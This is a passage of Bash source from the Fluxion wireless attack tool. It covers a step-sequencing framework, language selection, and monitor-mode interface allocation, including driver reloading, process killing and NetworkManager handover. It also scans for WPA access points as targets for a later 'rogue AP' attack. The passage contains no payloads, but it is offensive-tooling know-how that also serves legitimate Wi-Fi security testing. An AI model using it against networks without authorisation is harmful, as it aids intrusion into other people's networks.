    # Lower windows
    BOTTOMLEFT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y+0-0"
    BOTTOMRIGHT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y-0-0"
    BOTTOM="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y+$SCREEN_SIZE_MID_X-0"

    # Y mid
    LEFT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y+0-$SCREEN_SIZE_MID_Y"
    RIGHT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y-0+$SCREEN_SIZE_MID_Y"

    # Big
    TOPLEFTBIG="-geometry $NEW_SCREEN_SIZE_BIG_Xx$NEW_SCREEN_SIZE_BIG_Y+0+0"
    TOPRIGHTBIG="-geometry $NEW_SCREEN_SIZE_BIG_Xx$NEW_SCREEN_SIZE_BIG_Y-0+0"
  fi
}


# ============================================================ #
# ================= < Sequencing Framework > ================= #
# ============================================================ #
# The following lists some problems with the framework's design.
# The list below is a list of DESIGN FLAWS, not framework bugs.
# * Sequenced undo instructions' return value is being ignored.
# * A global is generated for every new namespace being used.
# * It uses eval too much, but it's bash, so that's not so bad.
# TODO: Try to fix this or come up with a better alternative.
declare -rA FLUXIONUndoable=( \
  ["set"]="unset" \
  ["prep"]="unprep" \
  ["run"]="halt" \
  ["start"]="stop" \
)

# Yes, I know, the identifiers are fucking ugly. If only we had
# some type of mangling with bash identifiers, that'd be great.
fluxion_do() {
  if [ ${#@} -lt 2 ]; then return -1; fi

  local -r __fluxion_do__namespace=$1
  local -r __fluxion_do__identifier=$2

  echo ">>> CALLING: ${__fluxion_do__namespace}_$__fluxion_do__identifier" >> "$FLUXIONOutputDevice"
  # Notice, the instruction will be adde to the Do Log
  # regardless of whether it succeeded or failed to execute.
  eval FXDLog_$__fluxion_do__namespace+=\("$__fluxion_do__identifier"\)
  echo ">>> ABOUT TO EVAL: ${__fluxion_do__namespace}_$__fluxion_do__identifier" >> "$FLUXIONOutputDevice"
  eval ${__fluxion_do__namespace}_$__fluxion_do__identifier "${@:3}"
  local result=$?
  echo ">>> RESULT: $result" >> "$FLUXIONOutputDevice"
  return $result
}

fluxion_undo() {
  if [ ${#@} -ne 1 ]; then return -1; fi

  local -r __fluxion_undo__namespace=$1

  # Removed read-only due to local constant shadowing bug.
  # I've reported the bug, we can add it when fixed.
  eval local __fluxion_undo__history=\("\${FXDLog_$__fluxion_undo__namespace[@]}"\)

  eval echo \$\{FXDLog_$__fluxion_undo__namespace[@]\} \
    >> $FLUXIONOutputDevice

  local __fluxion_undo__i
  for (( __fluxion_undo__i=${#__fluxion_undo__history[@]}; \
    __fluxion_undo__i > 0; __fluxion_undo__i-- )); do
    local __fluxion_undo__instruction=${__fluxion_undo__history[__fluxion_undo__i-1]}
    local __fluxion_undo__command=${__fluxion_undo__instruction%%_*}
    local __fluxion_undo__identifier=${__fluxion_undo__instruction#*_}

    echo "Do ${FLUXIONUndoable["$__fluxion_undo__command"]}_$__fluxion_undo__identifier" \
      >> $FLUXIONOutputDevice
    if eval ${__fluxion_undo__namespace}_${FLUXIONUndoable["$__fluxion_undo__command"]}_$__fluxion_undo__identifier; then
      echo "Undo-chain succeded." >> $FLUXIONOutputDevice
      eval FXDLog_$__fluxion_undo__namespace=\("${__fluxion_undo__history[@]::$__fluxion_undo__i}"\)
      eval echo History\: \$\{FXDLog_$__fluxion_undo__namespace[@]\} \
        >> $FLUXIONOutputDevice
      return 0
    fi
  done

  return -2 # The undo-chain failed.
}

fluxion_done() {
  if [ ${#@} -ne 1 ]; then return -1; fi

  local -r __fluxion_done__namespace=$1

  eval "FluxionDone=\${FXDLog_$__fluxion_done__namespace[-1]}"

  if [ ! "$FluxionDone" ]; then return 1; fi
}

fluxion_done_reset() {
  if [ ${#@} -ne 1 ]; then return -1; fi

  local -r __fluxion_done_reset__namespace=$1

  eval FXDLog_$__fluxion_done_reset__namespace=\(\)
}

fluxion_do_sequence() {
  if [ ${#@} -ne 2 ]; then return 1; fi

  # TODO: Implement an alternative, better method of doing
  # what this subroutine does, maybe using for-loop iteFLUXIONWindowRation.
  # The for-loop implementation must support the subroutines
  # defined above, including updating the namespace tracker.

  local -r __fluxion_do_sequence__namespace=$1

  # Removed read-only due to local constant shadowing bug.
  # I've reported the bug, we can add it when fixed.
  local __fluxion_do_sequence__sequence=("${!2}")

  if [ ${#__fluxion_do_sequence__sequence[@]} -eq 0 ]; then
    return -2
  fi

  local -A __fluxion_do_sequence__index=()

  local i
  for i in $(seq 0 $((${#__fluxion_do_sequence__sequence[@]} - 1))); do
    __fluxion_do_sequence__index["${__fluxion_do_sequence__sequence[i]}"]=$i
  done

  # Cap how many times any single instruction can be retried after an
  # undo-chain falls back to it, so a step that can never succeed (e.g. a
  # missing precondition) can't keep the sequence retrying forever.
  local -r __fluxion_do_sequence__maxRetries=3
  local -A __fluxion_do_sequence__retries=()

  # Start sequence with the first instruction available.
  local __fluxion_do_sequence__instructionIndex=0
  local __fluxion_do_sequence__instruction=${__fluxion_do_sequence__sequence[0]}
  echo "SEQUENCE: ${__fluxion_do_sequence__sequence[@]}" >> "$FLUXIONOutputDevice"
  while [ "$__fluxion_do_sequence__instruction" ]; do
    echo "INDEX=$__fluxion_do_sequence__instructionIndex INSTRUCTION=$__fluxion_do_sequence__instruction" >> "$FLUXIONOutputDevice"
    if ! fluxion_do $__fluxion_do_sequence__namespace $__fluxion_do_sequence__instruction; then
      if ! fluxion_undo $__fluxion_do_sequence__namespace; then
        return -2
      fi

      # Synchronize the current instruction's index by checking last.
      if ! fluxion_done $__fluxion_do_sequence__namespace; then
        return -3;
      fi

      __fluxion_do_sequence__instructionIndex=${__fluxion_do_sequence__index["$FluxionDone"]}

      if [ ! "$__fluxion_do_sequence__instructionIndex" ]; then
        return -4
      fi

      local __fluxion_do_sequence__retryKey=$((__fluxion_do_sequence__instructionIndex + 1))
      local __fluxion_do_sequence__retryCount=$(( \
        ${__fluxion_do_sequence__retries[$__fluxion_do_sequence__retryKey]:-0} + 1))
      __fluxion_do_sequence__retries[$__fluxion_do_sequence__retryKey]=$__fluxion_do_sequence__retryCount

      if [ $__fluxion_do_sequence__retryCount -gt $__fluxion_do_sequence__maxRetries ]; then
        echo "Sequence gave up: too many retries resuming at instruction '${__fluxion_do_sequence__sequence[$__fluxion_do_sequence__retryKey]}'." \
          >> $FLUXIONOutputDevice
        return -5
      fi
    else
      # Forward progress past this step: clear its retry budget so only a
      # genuine no-progress loop (a step that resumes and fails without ever
      # advancing) can hit the cap. User-initiated "go back" navigation
      # always advances again on the way forward, so it must not accumulate
      # toward the limit and eject the user to the attack menu.
      __fluxion_do_sequence__retries[$((__fluxion_do_sequence__instructionIndex + 1))]=0
      let __fluxion_do_sequence__instructionIndex++
    fi

    __fluxion_do_sequence__instruction=${__fluxion_do_sequence__sequence[$__fluxion_do_sequence__instructionIndex]}
    echo "Running next: $__fluxion_do_sequence__instruction" \
      >> $FLUXIONOutputDevice
  done
}


# ============================================================ #
# ================= < Load All Subroutines > ================= #
# ============================================================ #
fluxion_header() {
  format_apply_autosize "[%*s]\n"
  local verticalBorder=$FormatApplyAutosize

  format_apply_autosize "[%*s${CSRed}FLUXION $FLUXIONVersion${CSWht}.${CSBlu}$FLUXIONRevision$CSRed    <$CIRed F${CIYel}luxion$CIRed I${CIYel}s$CIRed T${CIYel}he$CIRed F${CIYel}uture$CClr$CSYel >%*s$CSBlu]\n"
  local headerTextFormat="$FormatApplyAutosize"

  fluxion_conditional_clear

  echo -e "$(printf "$CSRed$verticalBorder" "" | sed -r "s/ /~/g")"
  printf "$CSRed$verticalBorder" ""
  printf "$headerTextFormat" "" ""
  printf "$CSBlu$verticalBorder" ""
  echo -e "$(printf "$CSBlu$verticalBorder" "" | sed -r "s/ /~/g")$CClr"
  echo
  echo
}

# ======================= < Language > ======================= #
fluxion_unset_language() {
  FluxionLanguage=""

  if [ "$FLUXIONPreferencesFile" ]; then
    sed -i.backup "/FluxionLanguage=.\+/ d" "$FLUXIONPreferencesFile"
  fi
}

fluxion_set_language() {
  if [ ! "$FluxionLanguage" ]; then
    if [ "$FLUXIONAuto" ]; then
      FluxionLanguage="en"
    else
      # Get all languages available.
      local languageCodes
      readarray -t languageCodes < <(ls -1 language | sed -E 's/\.sh//')

      local languages
      readarray -t languages < <(
        head -n 3 language/*.sh |
        grep -E "^# native: " |
        sed -E 's/# \w+: //'
      )

      # Prepare choices array for io_query_choice
      local choices=()
      for i in "${!languageCodes[@]}"; do
        choices+=("${languageCodes[i]} / ${languages[i]}")
      done
      choices+=("Exit")

      io_query_choice "$FLUXIONVLine Select your language" choices[@]

      # Handle exit selection
      if [ "$IOQueryChoice" = "Exit" ]; then
        fluxion_handle_exit
      fi

      # Extract language code from selection (format: "code / name")
      FluxionLanguage=$(echo "$IOQueryChoice" | cut -d ' ' -f 1)

      echo # Do not remove.
    fi
  fi

  # Check if all language files are present for the selected language. Use a
  # process substitution (not a pipe) so the loop runs in THIS shell and a
  # missing-file flag is visible afterwards, instead of relying on the exit
  # status of a subshell'd `while`.
  local languageFileMissing=""
  while read language_dir; do
    if [ ! -e "$language_dir/${FluxionLanguage}.sh" ]; then
      echo -e "$FLUXIONVLine ${CYel}Warning${CClr}, missing language file:"
      echo -e "\t$language_dir/${FluxionLanguage}.sh"
      languageFileMissing=1
      break
    fi
  done < <(find -type d -name language)

  if [ "$languageFileMissing" ]; then # If a file is missing, fall back to english.
    echo -e "\n\n$FLUXIONVLine Falling back to English..."; sleep 5
    FluxionLanguage="en"
  fi

  source "$FLUXIONPath/language/$FluxionLanguage.sh"

  if [ "$FLUXIONPreferencesFile" ]; then
    if more $FLUXIONPreferencesFile | \
      grep -q "FluxionLanguage=.\+" &> /dev/null; then
      sed -r "s/FluxionLanguage=.+/FluxionLanguage=$FluxionLanguage/g" \
      -i.backup "$FLUXIONPreferencesFile"
    else
      echo "FluxionLanguage=$FluxionLanguage" >> "$FLUXIONPreferencesFile"
    fi
  fi
}

# ====================== < Interfaces > ====================== #
declare -A FluxionInterfaces=() # Global interfaces' registry.

fluxion_deallocate_interface() { # Release interfaces
  if [ ! "$1" ]; then return 1; fi

  local -r oldIdentifier=$1
  local -r newIdentifier=${FluxionInterfaces[$oldIdentifier]}

  # If the interface no longer exists (e.g. NetworkManager renamed it back
  # outside fluxion), purge any stale registry entries so a later allocation
  # doesn't short-circuit onto a dead interface name.
  if ! interface_is_real "$oldIdentifier"; then
    if [ "$newIdentifier" ]; then
      unset FluxionInterfaces[$oldIdentifier]
      unset FluxionInterfaces[$newIdentifier]
    fi
    return 1
  fi

  # Assure the interface is in the allocation table.
  if [ ! "$newIdentifier" ]; then return 2; fi

  local interfaceIdentifier=$newIdentifier
  echo -e "$CWht[$CSRed-$CWht] "$(
    io_dynamic_output "$FLUXIONDeallocatingInterfaceNotice"
  )"$CClr"

  if interface_is_wireless $oldIdentifier; then
    # If interface was allocated by airmon-ng, deallocate with it.
    if [[ "$oldIdentifier" == *"mon"* || "$oldIdentifier" == "prism"* ]]; then
      if ! airmon-ng stop $oldIdentifier &>> $FLUXIONOutputDevice; then
        return 4
      fi
    else
      # Attempt deactivating monitor mode on the interface.
      if ! interface_set_mode $oldIdentifier managed; then
        return 3
      fi

      # Attempt to restore the original interface identifier.
      if ! interface_reidentify "$oldIdentifier" "$newIdentifier"; then
        return 5
      fi
    fi

    # Hand the interface back to NetworkManager now that we're done with it.
    if [ -x "$(command -v nmcli)" ]; then
      nmcli device set "$newIdentifier" managed yes &>> $FLUXIONOutputDevice
    fi
  fi

  # Once successfully renamed, remove from allocation table.
  unset FluxionInterfaces[$oldIdentifier]
  unset FluxionInterfaces[$newIdentifier]
}

# Parameters: <interface_identifier>
# ------------------------------------------------------------ #
# Return 1: No interface identifier was passed.
# Return 2: Interface identifier given points to no interface.
# Return 3: Unable to determine interface's driver.
# Return 4: Fluxion failed to reidentify interface.
# Return 5: Interface allocation failed (identifier missing).
fluxion_allocate_interface() { # Reserve interfaces
  if [ ! "$1" ]; then
    echo "Allocation failed: no identifier" >> "$FLUXIONOutputDevice"
    return 1
  fi

  local -r identifier=$1
  echo "=== ALLOCATE: $identifier ===" >> "$FLUXIONOutputDevice"
  echo "FluxionInterfaces[$identifier] = '${FluxionInterfaces[$identifier]}'" >> "$FLUXIONOutputDevice"

  # If the interface is already in allocation table, we're done.
  if [ "${FluxionInterfaces[$identifier]+x}" ]; then
    echo "Interface already allocated: $identifier -> ${FluxionInterfaces[$identifier]}" >> "$FLUXIONOutputDevice"
    local mappedIdentifier="${FluxionInterfaces[$identifier]}"
    # The allocation is live if EITHER side of the bidirectional mapping
    # still exists. When the identifier passed is itself an already-renamed
    # interface (e.g. re-selecting fluxwl0 to also serve as the rogue AP),
    # the reverse mapping points at the now-gone original name, yet the
    # interface itself is real and must NOT be torn down and re-initialized.
    if interface_is_real "$identifier" || \
      interface_is_real "$mappedIdentifier"; then
      return 0
    fi
    echo "Stale allocation purged: $identifier -> $mappedIdentifier" >> "$FLUXIONOutputDevice"
    unset FluxionInterfaces[$identifier]
    unset FluxionInterfaces[$mappedIdentifier]
  fi

  if ! interface_is_real $identifier; then
    echo "Interface not real: $identifier" >> "$FLUXIONOutputDevice"
    return 2
  fi


  local interfaceIdentifier=$identifier
  echo -e "$CWht[$CSGrn+$CWht] "$(
    io_dynamic_output "$FLUXIONAllocatingInterfaceNotice"
  )"$CClr"


  if interface_is_wireless $identifier; then
    # Stop NetworkManager from managing the interface before we rename it
    # or change its mode. Otherwise NetworkManager can reassert the
    # interface's original name right after fluxion renames it, and the
    # two end up fighting over the name indefinitely.
    if [ -x "$(command -v nmcli)" ]; then
      nmcli device set "$identifier" managed no &>> $FLUXIONOutputDevice
    fi

    # Unblock wireless interfaces to make them available.
    echo -e "$FLUXIONVLine $FLUXIONUnblockingWINotice"
    rfkill unblock all &>> $FLUXIONOutputDevice

    if [ "$FLUXIONWIReloadDriver" ]; then
      # Get selected interface's driver details/info-descriptor.
      echo -e "$FLUXIONVLine $FLUXIONGatheringWIInfoNotice"

      if ! interface_driver "$identifier"; then
        echo -e "$FLUXIONVLine$CRed $FLUXIONUnknownWIDriverError"
        sleep 3
        return 3
      fi

      # Notice: This local is function-scoped, not block-scoped.
      local -r driver="$InterfaceDriver"

      # Unload the driver module from the kernel.
      rmmod -f $driver &>> $FLUXIONOutputDevice

      # Wait while interface becomes unavailable.
      echo -e "$FLUXIONVLine "$(
        io_dynamic_output $FLUXIONUnloadingWIDriverNotice
      )
      local driverUnloadWait=0
      while interface_physical "$identifier"; do
        sleep 1
        driverUnloadWait=$((driverUnloadWait + 1))
        if [ $driverUnloadWait -ge 15 ]; then
          echo -e "$FLUXIONVLine$CRed Driver \"$driver\" could not be unloaded (interface still present after 15s).$CClr"
          sleep 3
          return 3
        fi
      done
    fi

    if [ "$FLUXIONWIKillProcesses" ]; then
      # Get list of potentially troublesome programs.
      echo -e "$FLUXIONVLine $FLUXIONFindingConflictingProcessesNotice"

      # Kill potentially troublesome programs.
      echo -e "$FLUXIONVLine $FLUXIONKillingConflictingProcessesNotice"

      # TODO: Make the loop below airmon-ng independent.
      # Maybe replace it with a list of network-managers?
      local -a killExclude=()
      if [ "$FLUXIONKillExclude" ]; then
        IFS=',' read -ra killExclude <<< "$FLUXIONKillExclude"
      fi
      while IFS= read -r program; do
        [ -z "$program" ] && continue
        local excluded=""
        local keep
        for keep in "${killExclude[@]}"; do
          if [ "$program" = "$keep" ]; then excluded=1; break; fi
        done
        if [ "$excluded" ]; then
          echo "Sparing excluded process: $program" >> $FLUXIONOutputDevice
          continue
        fi
        killall "$program" &>> $FLUXIONOutputDevice
      done < <(timeout 5 airmon-ng check 2>/dev/null | awk '$1 ~ /^[0-9]+$/{print $2}')
    fi

    if [ "$FLUXIONWIReloadDriver" ]; then
      # Reload the driver module into the kernel.
      modprobe "$driver" &>> $FLUXIONOutputDevice

      # Wait while interface becomes available.
      echo -e "$FLUXIONVLine "$(
        io_dynamic_output $FLUXIONLoadingWIDriverNotice
      )
      local driverReloadWait=0
      while ! interface_physical "$identifier"; do
        sleep 1
        driverReloadWait=$((driverReloadWait + 1))
        if [ $driverReloadWait -ge 15 ]; then
          echo -e "$FLUXIONVLine$CRed Driver \"$driver\" reloaded but the interface did not reappear after 15s.$CClr"
          sleep 3
          return 3
        fi
      done
    fi

    # Set wireless flag to prevent having to re-query.
    local -r allocatingWirelessInterface=1
  fi

  # If we're using the interface library, reidentify now.
  # If usuing airmon-ng, let airmon-ng rename the interface.
  if [ ! $FLUXIONAirmonNG ]; then
    echo -e "$FLUXIONVLine $FLUXIONReidentifyingInterface"

    # Prevent interface-snatching by renaming the interface.
    if [ $allocatingWirelessInterface ]; then
      # Get next wireless interface to add to FluxionInterfaces global.
      fluxion_next_assignable_interface fluxwl
    else
      # Get next ethernet interface to add to FluxionInterfaces global.
      fluxion_next_assignable_interface fluxet
    fi

    if ! interface_reidentify $identifier $FluxionNextAssignableInterface; then
      return 4 # If reidentifying failed, abort immediately.
    fi
  fi

  if [ $allocatingWirelessInterface ]; then
    # Activate wireless interface monitor mode and save identifier.
    echo -e "$FLUXIONVLine $FLUXIONStartingWIMonitorNotice"

    # TODO: Consider the airmon-ng flag is set, monitor mode is
    # already enabled on the interface being allocated, and the
    # interface identifier is something non-airmon-ng standard.
    # The interface could already be in use by something else.
    # Snatching or crashing interface issues could occur.

    # NOTICE: Conditionals below populate newIdentifier on success.
    if [ $FLUXIONAirmonNG ]; then
      local -r newIdentifier=$(
        airmon-ng start $identifier |
        grep "monitor .* enabled" |
        grep -oP "wl[a-zA-Z0-9]+mon|mon[0-9]+|prism[0-9]+"
      )
    else
      # Attempt activating monitor mode on the interface.
      if interface_set_mode $FluxionNextAssignableInterface monitor; then
        # Register the new identifier upon consecutive successes.
        local -r newIdentifier=$FluxionNextAssignableInterface
      else
        # If monitor-mode switch fails, undo rename and abort.
        interface_reidentify $FluxionNextAssignableInterface $identifier
      fi
    fi
  fi

  # On failure to allocate the interface, we've got to abort.
  # Notice: If the interface was already in monitor mode and
  # airmon-ng is activated, WE didn't allocate the interface.
  if [ ! "$newIdentifier" -o "$newIdentifier" = "$identifier" ]; then
    echo -e "$FLUXIONVLine $FLUXIONInterfaceAllocationFailedError"
    sleep 3
    return 5
  fi

  # Register identifiers to allocation hash table.
  FluxionInterfaces[$newIdentifier]=$identifier
  FluxionInterfaces[$identifier]=$newIdentifier

  echo -e "$FLUXIONVLine $FLUXIONInterfaceAllocatedNotice"
  sleep 3

  # Notice: Interfaces are accessed with their original identifier
  # as the key for the global FluxionInterfaces hash/map/dictionary.
}

# Parameters: <interface_prefix>
# Description: Prints next available assignable interface name.
# ------------------------------------------------------------ #
fluxion_next_assignable_interface() {
  # Find next available interface by checking global hash AND physical interfaces
  local -r prefix=$1
  local index=0
  while [ "${FluxionInterfaces[$prefix$index]}" ] || interface_physical "$prefix$index"; do
    let index++
  done
  FluxionNextAssignableInterface="$prefix$index"
}

# Parameters: <interfaces:lambda> [<query>]
# Note: The interfaces lambda must print an interface per line.
# ------------------------------------------------------------ #
# Return -1: Go back
# Return  1: Missing interfaces lambda identifier (not passed).
fluxion_get_interface() {
  if ! type -t "$1" &> /dev/null; then return 1; fi

  if [ "$2" ]; then
    local -r interfaceQuery="$2"
  else
    local -r interfaceQuery=$FLUXIONInterfaceQuery
  fi

  # Auto mode: select first available interface (or --interface if specified).
  if [ "$FLUXIONAuto" ]; then
    # Use --interface hint only if it isn't already allocated.
    if [ "$FLUXIONInterface" ] && interface_is_wireless "$FLUXIONInterface" \
      && [ -z "${FluxionInterfaces[$FLUXIONInterface]+x}" ]; then
      FluxionInterfaceSelected="$FLUXIONInterface"
      interface_chipset "$FLUXIONInterface" 2>/dev/null
      interface_bands "$FLUXIONInterface" 2>/dev/null
      local __autoBandTag=""
      if [ "$InterfaceBands" ] && [ "$InterfaceBands" != "unknown" ]; then __autoBandTag="[$InterfaceBands] "; fi
      FluxionInterfaceSelectedInfo="${__autoBandTag}${InterfaceChipset:-}"
      FluxionInterfaceSelectedState="[+]"
      return 0
    fi
    local autoInterfaces
    readarray -t autoInterfaces < <($1)
    local autoIface
    for autoIface in "${autoInterfaces[@]}"; do
      # Skip interfaces already in use (allocated or renamed).
      if [ "$autoIface" ] \
        && [ -z "${FluxionInterfaces[$autoIface]+x}" ]; then
        FluxionInterfaceSelected="$autoIface"
        interface_chipset "$autoIface" 2>/dev/null
        interface_bands "$autoIface" 2>/dev/null
        local __autoBandTag2=""
        if [ "$InterfaceBands" ] && [ "$InterfaceBands" != "unknown" ]; then __autoBandTag2="[$InterfaceBands] "; fi
        FluxionInterfaceSelectedInfo="${__autoBandTag2}${InterfaceChipset:-}"
        FluxionInterfaceSelectedState="[+]"
        return 0
      fi
    done
    echo "Auto mode: no interfaces available." >> $FLUXIONOutputDevice
    return 1
  fi

  while true; do
    local candidateInterfaces
    readarray -t candidateInterfaces < <($1)
    local interfacesAvailable=()
    local interfacesAvailableInfo=()
    local interfacesAvailableBands=()
    local interfacesAvailableBus=()
    local interfacesAvailableColor=()
    local interfacesAvailableState=()

    # Gather information from all available interfaces.
    local candidateInterface
    for candidateInterface in "${candidateInterfaces[@]}"; do
      if [ ! "$candidateInterface" ]; then
        local skipOption=1
        continue
      fi

      interface_chipset "$candidateInterface"
      interface_bands "$candidateInterface" 2>/dev/null
      if [ "$InterfaceBands" ] && [ "$InterfaceBands" != "unknown" ]; then
        interfacesAvailableBands+=("[$InterfaceBands]")
      else
        interfacesAvailableBands+=("")
      fi
      if [ "$InterfaceHardwareBus" ]; then
        interfacesAvailableBus+=("[$InterfaceHardwareBus]")
      else
        interfacesAvailableBus+=("")
      fi
      interfacesAvailableInfo+=("$InterfaceChipset")

      # If it has already been allocated, we can use it at will.
      local candidateInterfaceAlt=${FluxionInterfaces["$candidateInterface"]}
      if [ "$candidateInterfaceAlt" ]; then
        # The candidate is already allocated. Show it regardless of whether
        # it's the original or renamed interface. User will select by what they see.
        interfacesAvailable+=("$candidateInterface")

        interfacesAvailableColor+=("$CGrn")
        interfacesAvailableState+=("[*]")
      else
        interfacesAvailable+=("$candidateInterface")

        interface_state "$candidateInterface"

        if [ "$InterfaceState" = "up" ]; then
          interfacesAvailableColor+=("$CPrp")
          interfacesAvailableState+=("[-]")
        else
          interfacesAvailableColor+=("$CClr")
          interfacesAvailableState+=("[+]")
        fi
      fi
    done

    # If only one interface exists and it's not unavailable, choose it.
    if [ "${#interfacesAvailable[@]}" -eq 1 -a \
      "${interfacesAvailableState[0]}" != "[-]" -a \
      "$skipOption" == "" ]; then FluxionInterfaceSelected="${interfacesAvailable[0]}"
      FluxionInterfaceSelectedState="${interfacesAvailableState[0]}"
      FluxionInterfaceSelectedInfo="${interfacesAvailableInfo[0]}"
      break
    else
      if [ $skipOption ]; then
        interfacesAvailable+=("$FLUXIONGeneralSkipOption")
        interfacesAvailableColor+=("$CClr")
        interfacesAvailableBands+=("")
        interfacesAvailableBus+=("")
      fi

      interfacesAvailable+=(
        "$FLUXIONGeneralRepeatOption"
        "$FLUXIONGeneralBackOption"
      )

      interfacesAvailableColor+=(
        "$CClr"
        "$CClr"
      )

      interfacesAvailableBands+=("" "")
      interfacesAvailableBus+=("" "")

      local __ifaceMaxLen=8
      local __ifaceEntry
      for __ifaceEntry in "${interfacesAvailable[@]}"; do
        [ ${#__ifaceEntry} -gt $__ifaceMaxLen ] && __ifaceMaxLen=${#__ifaceEntry}
      done

      local __bandMaxLen=0
      local __bandEntry
      for __bandEntry in "${interfacesAvailableBands[@]}"; do
        [ ${#__bandEntry} -gt $__bandMaxLen ] && __bandMaxLen=${#__bandEntry}
      done

      local __busMaxLen=0
      local __busEntry
      for __busEntry in "${interfacesAvailableBus[@]}"; do
        [ ${#__busEntry} -gt $__busMaxLen ] && __busMaxLen=${#__busEntry}
      done

      format_apply_autosize \
        "$CRed[$CSYel%1d$CClr$CRed]%b %-${__ifaceMaxLen}b %3s %-${__bandMaxLen}s %-${__busMaxLen}s$CClr %-*.*s\n"

      io_query_format_fields \
        "$FLUXIONVLine $interfaceQuery" "$FormatApplyAutosize" \
        interfacesAvailableColor[@] interfacesAvailable[@] \
        interfacesAvailableState[@] interfacesAvailableBands[@] \
        interfacesAvailableBus[@] interfacesAvailableInfo[@]

      echo

      case "${IOQueryFormatFields[1]}" in
        "$FLUXIONGeneralSkipOption")
          FluxionInterfaceSelected=""
          FluxionInterfaceSelectedState=""
          FluxionInterfaceSelectedInfo=""
          return 0;;
        "$FLUXIONGeneralRepeatOption") continue;;
        "$FLUXIONGeneralBackOption") return -1;;
        *)
          FluxionInterfaceSelected="${IOQueryFormatFields[1]}"
          FluxionInterfaceSelectedState="${IOQueryFormatFields[2]}"
          FluxionInterfaceSelectedInfo="${IOQueryFormatFields[5]}"
          break;;
      esac
    fi
  done
}


# ============== < Fluxion Target Subroutines > ============== #
# Parameters: interface [ channel(s) [ band(s) ] ]
# ------------------------------------------------------------ #
# Return 1: Missing monitor interface.
# Return 2: Xterm failed to start airmon-ng.
# Return 3: Invalid capture file was generated.
# Return 4: No candidates were detected.
fluxion_target_get_candidates() {
  # Assure a valid wireless interface for scanning was given.
  if [ ! "$1" ] || ! interface_is_wireless "$1"; then return 1; fi

  echo -e "$FLUXIONVLine $FLUXIONStartingScannerNotice"
  echo -e "$FLUXIONVLine $FLUXIONStartingScannerTip"

  # Assure all previous scan results have been cleared.
  sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"

  # Begin scanner and output all results to "dump-01.csv."
  local channelParam="${2:+--channel $2}"
  local bandParam="${3:+--band $3}"
  local scanCmd="airodump-ng -Mat WPA $channelParam $bandParam -w \"$FLUXIONWorkspacePath/dump\" $1"

  if [ "$FLUXIONAuto" ]; then
    # In auto mode, run scanner for --scan-time seconds then kill it.
    fluxion_status "SCAN_START interface=$1 duration=${FLUXIONScanTime}s"
    local scannerPID
    fluxion_window_open scannerPID "$FLUXIONScannerHeader" \
      "$TOPLEFTBIG" "#000000" "#FFFFFF" "$scanCmd"
    sleep "$FLUXIONScanTime"
    fluxion_window_close scannerPID
    # Give airodump-ng a moment to flush output files.
    sleep 1
  else
    if ! fluxion_window_open "" "$FLUXIONScannerHeader" \
      "$TOPLEFTBIG" "#000000" "#FFFFFF" "$scanCmd" 2>> $FLUXIONOutputDevice; then
      echo -e "$FLUXIONVLine$CRed $FLUXIONGeneralXTermFailureError"
      sleep 5
      return 2
    fi
  fi

  # Sanity check the capture files generated by the scanner.
  # If the file doesn't exist, or if it's empty, abort immediately.
  if [ ! -f "$FLUXIONWorkspacePath/dump-01.csv" -o \
    ! -s "$FLUXIONWorkspacePath/dump-01.csv" ]; then
    sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"
    return 3
  fi

  # Syntheize scan opeFLUXIONWindowRation results from output file "dump-01.csv."
  echo -e "$FLUXIONVLine $FLUXIONPreparingScannerResultsNotice"
  # WARNING: The code below may break with different version of airmon-ng.
  # The times matching operator "{n}" isn't supported by mawk (alias awk).
  # readarray FLUXIONTargetCandidates < <(
  #   gawk -F, 'NF==15 && $1~/([A-F0-9]{2}:){5}[A-F0-9]{2}/ {print $0}'
  #   $FLUXIONWorkspacePath/dump-01.csv
  # )
  # readarray FLUXIONTargetCandidatesClients < <(
  #   gawk -F, 'NF==7 && $1~/([A-F0-9]{2}:){5}[A-F0-9]{2}/ {print $0}'
  #   $FLUXIONWorkspacePath/dump-01.csv
  # )
  local -r matchMAC="([A-F0-9][A-F0-9]:)+[A-F0-9][A-F0-9]"
  readarray FluxionTargetCandidates < <(
    awk -F, "NF>=15 && length(\$1)==17 && \$1~/$matchMAC/ {print \$0}" \
    "$FLUXIONWorkspacePath/dump-01.csv"
  )
  readarray FluxionTargetCandidatesClients < <(
    awk -F, "NF>=7 && length(\$1)==17 && \$1~/$matchMAC/ {print \$0}" \
    "$FLUXIONWorkspacePath/dump-01.csv"
  )

  # Note: Don't cleanup dump* files yet - we need dump-01.kismet.netxml
  # for vendor lookup in fluxion_get_target()

  fluxion_status "SCAN_COMPLETE candidates=${#FluxionTargetCandidates[@]}"

  if [ ${#FluxionTargetCandidates[@]} -eq 0 ]; then
    # Cleanup on failure
    sandbox_remove_workfile "$FLUXIONWorkspacePath/dump*"
    echo -e "$FLUXIONVLine $FLUXIONScannerDetectedNothingNotice"
    sleep 3
    return 4
  fi
}


fluxion_get_target() {
  # Assure a valid wireless interface for scanning was given.
  if [ ! "$1" ] || ! interface_is_wireless "$1"; then return 1; fi

  local -r interface=$1

  if [ "$FLUXIONAuto" ]; then
    # Auto mode: use --band if provided, otherwise infer from channel or default to 2.4GHz.
    if [ "$FLUXIONBand" ]; then
      local band="$FLUXIONBand"
    elif [ "$FluxionTargetChannel" ]; then
      # Derive the band from EVERY channel in the list, not just the first,
      # so a mixed-band request like "1,36" scans both 2.4GHz and 5GHz instead
      # of silently dropping the 5GHz channels.
      local band="" __ch __has24="" __has5=""
      for __ch in $(echo "$FluxionTargetChannel" | grep -oE '[0-9]+'); do
        if [ "$__ch" -le 14 ]; then __has24=1; else __has5=1; fi
      done
      if [ "$__has24" ] && [ "$__has5" ]; then band="abg"
      elif [ "$__has5" ]; then band="a"
      elif [ "$__has24" ]; then band="bg"
      fi
    else
      local band="bg"
    fi
    fluxion_target_get_candidates $interface "$FluxionTargetChannel" "$band"

    # Abort if errors occured while searching for candidates.
    if [ $? -ne 0 ]; then return 2; fi
  else
    # Loop the channel selection so a scan that finds no access points
    # returns the user to this prompt (the previous step) instead of
    # aborting all the way back to the attack-selection menu.
    while true; do
